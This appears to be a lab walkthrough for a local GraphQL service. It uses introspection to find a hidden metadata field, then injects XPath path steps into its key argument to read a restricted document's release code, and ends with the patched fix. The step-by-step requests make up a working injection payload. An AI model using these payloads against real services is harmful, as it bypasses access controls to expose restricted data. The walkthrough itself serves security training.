# GQL-02 · Workplace GraphQL: a field only introspection shows

**Goal:** read the release code of the restricted document DOC-2026-0006 (Records Retention Policy).
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0. **API:** GraphQL, `http://127.0.0.1:8780/graphql`.

1. Get an API token:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

2. Open a document the way the web client does. Save the body below as `document.json`:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "query ($id: ID!) { document(id: $id) { id title type owner department updated classification } }",
    "variables": {"id": "DOC-2026-0047"}}
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data @document.json http://127.0.0.1:8780/graphql
   ```

   With `"id": "DOC-2026-0006"` the answer is `{"data": {"document": null}}`: the document is restricted.
3. Introspection is on. Ask for the fields of `Document`:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "{ __type(name: \"Document\") { fields { name description args { name type { kind ofType { name } } } } } }"}
   ```

   Besides the fields the web client reads, there is `metadata(key: String!): String`, "a metadata property
   exported to the records-management system: language, audience, format, pages, source or review-cycle".
4. Read one:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "query ($id: ID!, $key: String!) { document(id: $id) { id title metadata(key: $key) } }",
    "variables": {"id": "DOC-2026-0047", "key": "language"}}
   ```

   The answer holds `"metadata": "en-GB"`. The query log on the dashboard shows the expression,
   `string(metadata/language)`, evaluated with the document element as the context node.
5. The key is a path step. `..` goes up one level: `../..` is the registry root above the document. Read the title
   of the restricted document through the document you are allowed to open:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "query ($id: ID!, $key: String!) { document(id: $id) { id metadata(key: $key) } }",
    "variables": {"id": "DOC-2026-0047", "key": "../../document[@id='DOC-2026-0006']/title"}}
   ```

   `"metadata": "Records Retention Policy"`, although `document(id: "DOC-2026-0006")` is null.
6. Read its release code. Save the body below as `code.json`:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "query ($id: ID!, $key: String!) { document(id: $id) { id metadata(key: $key) } }",
    "variables": {"id": "DOC-2026-0047", "key": "../../document[@id='DOC-2026-0006']/release/@code"}}
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data @code.json http://127.0.0.1:8780/graphql
   ```

   `"metadata"` holds the 8-character release code. The lab is solved.
7. The patched build only accepts the six documented keys (the error lists them, `extensions.code`
   `VALIDATION`) and compares the key with `name()` as a `DOMXPath::quote()` literal.
